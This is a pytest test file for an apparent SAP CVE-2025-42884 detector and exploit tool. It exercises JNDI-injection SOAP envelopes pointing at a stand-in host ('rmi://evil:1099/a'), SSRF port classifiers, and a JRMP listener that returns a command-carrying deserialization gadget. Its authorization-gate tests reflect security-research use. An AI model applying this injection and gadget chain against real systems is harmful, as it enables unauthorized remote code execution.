#!/usr/bin/env python3
"""Tests for the CVE-2025-42884 detector/SSRF/exploit (sap_cve_2025_42884.py).

Offline only: the SOAP envelope builder, the pure timing/port classifiers, the
WSDL op parser and the dataclass are exercised with no live AS Java node.  The
envelope assertions pin the exact shape that was live-validated against SJJ
(192.168.2.192:50200): document/literal, qualified namespaces, per-operation
request fields.
"""

import os
import sys

import pytest

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))
import modules  # noqa: F401  — registers modules/* subdir paths

import sap_cve_2025_42884 as m
from sap_cve_2025_42884 import (
    build_envelope,
    classify_timing,
    classify_port_timing,
    _parse_ops,
    _jndi_env,
    _remarshal_for_rmi,
    _remarshal_counted,
    _jrmp_return_frame,
    _build_sapojo_rmi_gadget,
    Posture42884,
    V_INJECTION_LIVE,
    V_PATCHED,
    PORT_OPEN,
    PORT_CLOSED,
    PORT_FILTERED,
    RMI_FACTORY,
    NS_PCMSI,
    NS_PCMWS,
)


# --------------------------------------------------------------------------
# SOAP envelope builder
# --------------------------------------------------------------------------

def test_envelope_namespaces_and_op():
    xml = build_envelope("lookup", "pcmprobe",
                         _jndi_env("rmi://127.0.0.1:1/x"))
    assert 'xmlns:ns="%s"' % NS_PCMSI in xml
    assert 'xmlns:p="%s"' % NS_PCMWS in xml
    assert "<ns:lookup " in xml and "</ns:lookup>" in xml
    assert "<ns:name>pcmprobe</ns:name>" in xml
    assert "<ns:env>" in xml and "<ns:locale>en</ns:locale>" in xml


def test_envelope_env_pairs_are_the_jndi_injection():
    xml = build_envelope("lookup", "x",
                         _jndi_env("rmi://evil:1099/a"))
    assert ("<p:EnvironmentElement><p:id>java.naming.factory.initial</p:id>"
            "<p:value>%s</p:value></p:EnvironmentElement>" % RMI_FACTORY) in xml
    assert ("<p:EnvironmentElement><p:id>java.naming.provider.url</p:id>"
            "<p:value>rmi://evil:1099/a</p:value></p:EnvironmentElement>") in xml


def test_envelope_request_fields_per_op():
    # PcmRequest booleans are always present.
    for op in ("lookup", "search", "list"):
        xml = build_envelope(op, "x", [])
        assert "<p:addCatalogNodeCapabilities>false</p:addCatalogNodeCapabilities>" in xml
        assert "<p:returnPermissionsAspect>false</p:returnPermissionsAspect>" in xml
    # list extends with depth/fromIndex/toIndex (the field whose absence the live
    # server rejected with "[urn:com.sap.portal.pcm.ws]<depth> is required").
    lst = build_envelope("list", "x", [])
    assert "<p:depth>0</p:depth>" in lst
    assert "<p:fromIndex>0</p:fromIndex>" in lst and "<p:toIndex>0</p:toIndex>" in lst
    assert "<p:depth>" not in build_envelope("lookup", "x", [])
    # search extends with its own fields.
    srch = build_envelope("search", "x", [])
    assert "<p:countLimit>1</p:countLimit>" in srch and "<p:searchScope>0</p:searchScope>" in srch


def test_envelope_escapes_hostile_values():
    xml = build_envelope("lookup", "a<b>&\"c",
                         [("k", 'ldap://h/"><x')])
    assert "a<b>" not in xml and "&lt;b&gt;" in xml
    assert '"><x' not in xml and "&quot;&gt;&lt;x" in xml


def test_envelope_rejects_bad_op():
    with pytest.raises(ValueError):
        build_envelope("delete", "x", [])


# --------------------------------------------------------------------------
# Timing oracle classifier (the dim-2 verdict core)
# --------------------------------------------------------------------------

def test_classify_timing_consumed_on_large_delta():
    # SJJ live numbers: control ~10ms, closed loopback ~1034ms.
    consumed, reason = classify_timing(10.0, 1034.0, open_ms=81.0)
    assert consumed is True
    assert "env is consumed" in reason


def test_classify_timing_patched_when_no_differential():
    # Patched / env-ignored: closed-port probe is control-like.
    consumed, reason = classify_timing(12.0, 14.0, open_ms=13.0)
    assert consumed is False
    assert "did not change" in reason


def test_classify_timing_requires_both_abs_and_ratio():
    # Big ratio but tiny absolute delta → not decisive.
    assert classify_timing(1.0, 50.0)[0] is False          # Δ49ms < 250ms
    # Big absolute delta but <3x ratio → not decisive on the primary signal.
    assert classify_timing(500.0, 800.0)[0] is False        # 1.6x


def test_classify_timing_open_divergence_is_secondary_signal():
    consumed, reason = classify_timing(10.0, 12.0, open_ms=400.0)
    assert consumed is True
    assert "attacker-directed connect" in reason


# --------------------------------------------------------------------------
# SSRF per-port classifier
# --------------------------------------------------------------------------

def test_classify_port_open_closed_filtered():
    to = 8000.0
    assert classify_port_timing(18.0, 75.0, to) == PORT_OPEN        # fast non-RMI
    assert classify_port_timing(18.0, 1034.0, to) == PORT_CLOSED    # RMI retry
    assert classify_port_timing(18.0, 7600.0, to) == PORT_FILTERED  # hang ~= timeout


# --------------------------------------------------------------------------
# WSDL op parsing + dataclass
# --------------------------------------------------------------------------

def test_parse_ops():
    wsdl = ('<wsdl:binding><wsdl:operation name="list"/>'
            '<wsdl:operation name="lookup"/><wsdl:operation name="search"/>'
            '</wsdl:binding>')
    assert _parse_ops(wsdl) == ["list", "lookup", "search"]


def test_posture_to_dict_roundtrips():
    p = Posture42884(host="h", port=50200, verdict=V_INJECTION_LIVE,
                     operations=["lookup"], control_ms=10.0, closed_ms=1000.0)
    d = p.to_dict()
    assert d["verdict"] == V_INJECTION_LIVE and d["port"] == 50200
    assert d["operations"] == ["lookup"]


def test_sandbox_ships_empty():
    # Safety: the authorisation gate must never ship pre-populated.
    assert m.SANDBOX_AUTHORIZED == {}


def test_exploit_gate_refuses_unauthorised_host():
    # Not forced+confirmed and host not in SANDBOX_AUTHORIZED → hard exit.
    with pytest.raises(SystemExit):
        m.exploit_42884("10.11.12.13", "rmi://x:1/y", force=False, confirmed=False)


def test_rce_gate_refuses_unauthorised_host():
    # The full-RCE driver gates the SAME way, BEFORE binding any socket or
    # building a gadget.
    with pytest.raises(SystemExit):
        m.rce_42884("10.11.12.13", "id", "127.0.0.1", 1099,
                    force=False, confirmed=False)


# --------------------------------------------------------------------------
# RMI re-marshaller — inserts the null codebase annotation after every class
# descriptor (what sun.rmi.server.MarshalOutputStream writes and the victim's
# MarshalInputStream expects).
# --------------------------------------------------------------------------

def test_remarshal_inserts_tc_null_after_class_descriptor():
    # Minimal hand-built stream: one serializable object of class "A", no fields,
    # no write method, null superclass.
    stream = (b"\xac\xed\x00\x05"                       # magic
              b"\x73"                                   # TC_OBJECT
              b"\x72"                                   # TC_CLASSDESC
              b"\x00\x01A"                              # class name "A"
              b"\x00\x00\x00\x00\x00\x00\x00\x00"       # serialVersionUID
              b"\x02"                                   # SC_SERIALIZABLE
              b"\x00\x00"                               # 0 fields
              b"\x78"                                   # TC_ENDBLOCKDATA
              b"\x70")                                  # null superclass
    out, inserted, consumed = _remarshal_counted(stream)
    assert consumed == len(stream)                      # whole stream walked
    assert inserted == 1                                # one class descriptor
    expected = (b"\xac\xed\x00\x05\x73\x72\x00\x01A"
                b"\x00\x00\x00\x00\x00\x00\x00\x00\x02\x00\x00"
                b"\x70"                                 # <-- inserted annotation
                b"\x78\x70")
    assert bytes(out) == expected
    assert _remarshal_for_rmi(stream) == expected


def test_remarshal_rejects_non_serialized_header():
    with pytest.raises(ValueError):
        _remarshal_for_rmi(b"not-a-serialized-stream")


# --------------------------------------------------------------------------
# JRMP exceptional-return framing (ysoserial JRMPListener wire format)
# --------------------------------------------------------------------------

def test_jrmp_return_frame_shape():
    gadget = b"\xac\xed\x00\x05" + b"PAYLOAD"
    frame = _jrmp_return_frame(gadget)
    # 0x51 Return | fresh AC ED 00 05 | 0x77 len | 0x02 + 14-byte UID | body
    assert frame == (b"\x51" + b"\xac\xed\x00\x05" + b"\x77" + b"\x0f"
                     + b"\x02" + b"\x00" * 14 + b"PAYLOAD")


def test_jrmp_return_frame_rejects_bad_header():
    with pytest.raises(ValueError):
        _jrmp_return_frame(b"nope")


# --------------------------------------------------------------------------
# Gadget reuse — CVE-2025-31324's SAPojoChain, re-marshalled for RMI
# --------------------------------------------------------------------------

def test_build_sapojo_rmi_gadget_reuses_31324_and_remarshals():
    from sap_cve_2025_31324 import _build_cmd_payload     # flat sibling import
    plain = _build_cmd_payload("id", use_75_uid=True)
    g = _build_sapojo_rmi_gadget("id", use_75_uid=True)
    assert g[:4] == b"\xac\xed\x00\x05"
    # the re-marshalled gadget is exactly the plain gadget + one annotation per
    # class descriptor
    _out, inserted, consumed = _remarshal_counted(plain)
    assert consumed == len(plain)
    assert len(g) == len(plain) + inserted
    assert inserted >= 20                               # SDO chain is descriptor-heavy
    # and it frames cleanly as a JRMP return
    frame = _jrmp_return_frame(g)
    assert frame[:5] == b"\x51\xac\xed\x00\x05"
    assert frame.endswith(g[4:])


def test_build_sapojo_rmi_gadget_uid_variants_differ_same_length():
    g74 = _build_sapojo_rmi_gadget("id", use_75_uid=False)
    g75 = _build_sapojo_rmi_gadget("id", use_75_uid=True)
    assert g74 != g75                                   # UID swap took effect
    assert len(g74) == len(g75)                         # 8-byte-for-8-byte swap


def test_build_sapojo_rmi_gadget_embeds_command():
    g = _build_sapojo_rmi_gadget("ZZ_marker_cmd", use_75_uid=True)
    assert b"ZZ_marker_cmd" in g                        # command rides in the gadget


# --------------------------------------------------------------------------
# JRMP return server — end-to-end on loopback (no live SAP node)
# --------------------------------------------------------------------------

def test_jrmp_return_server_delivers_frame_on_lookup():
    import socket as _s

    gadget = b"\xac\xed\x00\x05" + b"GADGETBYTES"
    frame = _jrmp_return_frame(gadget)
    srv = m._JRMPReturnServer(0, frame, bind="127.0.0.1", accept_timeout=5.0)
    srv.start_listening()                               # binds (port 0 → ephemeral)
    try:
        port = srv._srv.getsockname()[1]
        c = _s.create_connection(("127.0.0.1", port), timeout=5)
        c.settimeout(5)
        c.sendall(b"JRMI\x00\x02\x4b")                  # JRMP StreamProtocol handshake
        ack = c.recv(256)
        assert ack[:1] == b"\x4e"                       # ProtocolAck
        # fake endpoint + lookup Call: the 0x50 Call marker must sit past offset 10
        c.sendall(b"\x00" * 10 + b"\x50" + b"\x00\x00")
        c.shutdown(_s.SHUT_WR)                          # EOF → server's drain returns at once
        got = b""
        while True:
            chunk = c.recv(4096)
            if not chunk:
                break
            got += chunk
        c.close()
        assert got == frame                             # exact gadget return delivered
        srv.join(timeout=5)
        assert srv.gadget_sent is True
        assert srv.connect_backs and srv.connect_backs[0].startswith("127.0.0.1:")
    finally:
        srv.stop()
        srv.join(timeout=2)
